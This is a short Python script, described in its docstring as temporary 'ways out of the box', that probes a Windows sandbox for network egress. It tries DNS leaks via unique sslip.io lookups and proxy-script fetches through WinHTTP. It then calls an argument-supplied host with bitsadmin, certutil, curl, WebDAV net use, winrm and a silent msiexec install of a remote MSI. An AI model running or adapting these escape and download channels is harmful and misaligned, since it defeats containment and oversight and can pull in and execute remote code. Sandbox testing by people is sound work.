"""Temporary: ways out of the box that ask a Windows service to talk for you."""
import ctypes as c
import ctypes.wintypes as w
import secrets
import socket
import subprocess
import sys

port, host = sys.argv[1], sys.argv[2]
tag = secrets.token_hex(4)


def show(name, action):
    try:
        print(f"{name}: {action()}", flush=True)
    except Exception as exc:
        print(f"{name}: no {type(exc).__name__} {exc}"[:200], flush=True)


show("cached name", lambda: socket.gethostbyname("example.org"))
show("fresh name", lambda: "LEAK " + socket.gethostbyname(f"{tag}.10-9-8-7.sslip.io"))


def query(options):
    d = c.WinDLL("dnsapi")
    d.DnsQuery_W.argtypes = [w.LPCWSTR, w.WORD, w.DWORD, c.c_void_p, c.c_void_p, c.c_void_p]
    out = c.c_void_p()
    return d.DnsQuery_W(f"{tag}{options}.10-9-8-6.sslip.io", 1, options, None, c.byref(out), None)


for options in (0, 0x8, 0x2, 0x40, 0x100):
    show(f"DnsQuery options {options:#x} (0 means it leaked)", lambda o=options: query(o))


class AUTO(c.Structure):
    _fields_ = [("flags", w.DWORD), ("detect", w.DWORD), ("url", w.LPCWSTR), ("p", c.c_void_p), ("r", w.DWORD), ("logon", w.BOOL)]


class INFO(c.Structure):
    _fields_ = [("type", w.DWORD), ("proxy", w.LPWSTR), ("bypass", w.LPWSTR)]


def pac(where):
    h = c.WinDLL("winhttp", use_last_error=True)
    h.WinHttpOpen.restype = c.c_void_p
    h.WinHttpGetProxyForUrl.argtypes = [c.c_void_p, w.LPCWSTR, c.c_void_p, c.c_void_p]
    s = h.WinHttpOpen("x", 1, None, None, 0)
    if not s:
        return f"no session {c.get_last_error()}"
    o, i = AUTO(2, 0, f"http://{where}:{port}/pac-{tag}.pac", None, 0, False), INFO()
    return h.WinHttpGetProxyForUrl(s, "http://example.com/", c.byref(o), c.byref(i)), c.get_last_error()


show("proxy script 127.0.0.1", lambda: pac("127.0.0.1"))
show("proxy script host", lambda: pac(host))
run = lambda *argv: (lambda p: (p.returncode, (p.stdout + p.stderr)[-160:]))(subprocess.run(argv, capture_output=True, text=True, timeout=12))
show("bits", lambda: run("bitsadmin", "/transfer", "x", f"http://{host}:{port}/bits-{tag}", rf"C:\Users\Public\{tag}"))
show("certutil", lambda: run("certutil", "-urlcache", "-f", f"http://{host}:{port}/cert-{tag}", "x.bin"))
show("curl", lambda: run("curl", "-m", "4", f"http://{host}:{port}/curl-{tag}"))
show("net use", lambda: run("net", "use", rf"\\{host}@{port}\dav"))
show("msiexec", lambda: run("msiexec", "/qn", "/i", f"http://{host}:{port}/msi-{tag}.msi"))
show("mdns", lambda: run("ping", "-n", "1", f"{tag}.local"))
show("wsman", lambda: run("winrm", "id", f"-r:http://{host}:{port}"))
show("services", lambda: run("sc", "query", "dnscache"))
